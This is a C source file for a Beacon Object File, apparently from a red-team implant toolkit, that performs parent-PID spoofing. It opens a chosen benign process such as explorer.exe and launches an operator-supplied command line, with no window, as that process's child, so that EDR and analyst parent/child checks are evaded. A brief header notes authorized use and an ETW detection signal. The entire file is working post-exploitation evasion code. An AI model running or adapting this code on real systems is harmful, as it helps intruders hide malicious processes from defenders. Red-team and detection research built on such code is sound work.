/* ppid-spoof.c — Sprint 3 PPID-spoofing BOF.
 *
 * Launches a child process whose parent is a chosen, benign process (e.g.
 * explorer.exe) instead of the implant. Parent-PID heuristics used by EDR and
 * analysts ("why is this signed office app a child of a random binary?") are
 * defeated: the new process appears to descend from the spoofed parent.
 *
 * Technique: OpenProcess(PROCESS_CREATE_PROCESS) on the target parent, then
 * CreateProcessA with EXTENDED_STARTUPINFO_PRESENT and a proc-thread attribute
 * list carrying PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = the parent handle.
 *
 * Args (packed by the operator via BeaconData): <int parentPid> <str commandLine>
 *
 * AUTHORIZED USE ONLY. Detection: README.md (creation-time parent/child
 * attribute anomaly; ETW Microsoft-Windows-Kernel-Process ProcessStart with a
 * parent that never actually spawned a child).
 */
#include "bofdefs.h"

#ifdef _WIN32

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);
    int parentPid = BeaconDataInt(&parser);
    int cmdLen = 0;
    char *cmdline = BeaconDataExtract(&parser, &cmdLen);

    if (parentPid <= 0 || cmdline == 0 || cmdLen <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "usage: ppid-spoof <parentPid> <commandLine>");
        return;
    }

    HANDLE hParent = KERNEL32$OpenProcess(PROCESS_CREATE_PROCESS, 0, (DWORD)parentPid);
    if (!hParent) {
        BeaconPrintf(CALLBACK_ERROR, "OpenProcess(%d) failed: %lu", parentPid, KERNEL32$GetLastError());
        return;
    }

    /* Size, allocate and initialize the attribute list for one attribute. */
    SIZE_T attrSize = 0;
    KERNEL32$InitializeProcThreadAttributeList(0, 1, 0, &attrSize);
    HANDLE heap = KERNEL32$GetProcessHeap();
    void *attrList = KERNEL32$HeapAlloc(heap, HEAP_ZERO_MEMORY, attrSize);
    if (!attrList) {
        BeaconPrintf(CALLBACK_ERROR, "HeapAlloc(%llu) failed", (u64)attrSize);
        KERNEL32$CloseHandle(hParent);
        return;
    }
    if (!KERNEL32$InitializeProcThreadAttributeList(attrList, 1, 0, &attrSize)) {
        BeaconPrintf(CALLBACK_ERROR, "InitializeProcThreadAttributeList failed: %lu", KERNEL32$GetLastError());
        goto cleanup;
    }
    if (!KERNEL32$UpdateProcThreadAttribute(attrList, 0,
            PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParent, sizeof(HANDLE), 0, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "UpdateProcThreadAttribute failed: %lu", KERNEL32$GetLastError());
        KERNEL32$DeleteProcThreadAttributeList(attrList);
        goto cleanup;
    }

    STARTUPINFOEXA si;
    /* zero the struct (freestanding — no memset) */
    for (u64 i = 0; i < sizeof(si); i++) ((u8 *)&si)[i] = 0;
    si.StartupInfo.cb = sizeof(STARTUPINFOEXA);
    si.lpAttributeList = attrList;

    PROCESS_INFORMATION pi;
    for (u64 i = 0; i < sizeof(pi); i++) ((u8 *)&pi)[i] = 0;

    BOOL ok = KERNEL32$CreateProcessA(0, cmdline, 0, 0, 0,
        EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW, 0, 0, &si, &pi);

    KERNEL32$DeleteProcThreadAttributeList(attrList);

    if (!ok) {
        BeaconPrintf(CALLBACK_ERROR, "CreateProcessA failed: %lu", KERNEL32$GetLastError());
        goto cleanup;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "spawned pid %lu with spoofed parent %d", pi.dwProcessId, parentPid);
    KERNEL32$CloseHandle(pi.hThread);
    KERNEL32$CloseHandle(pi.hProcess);

cleanup:
    KERNEL32$HeapFree(heap, 0, attrList);
    KERNEL32$CloseHandle(hParent);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
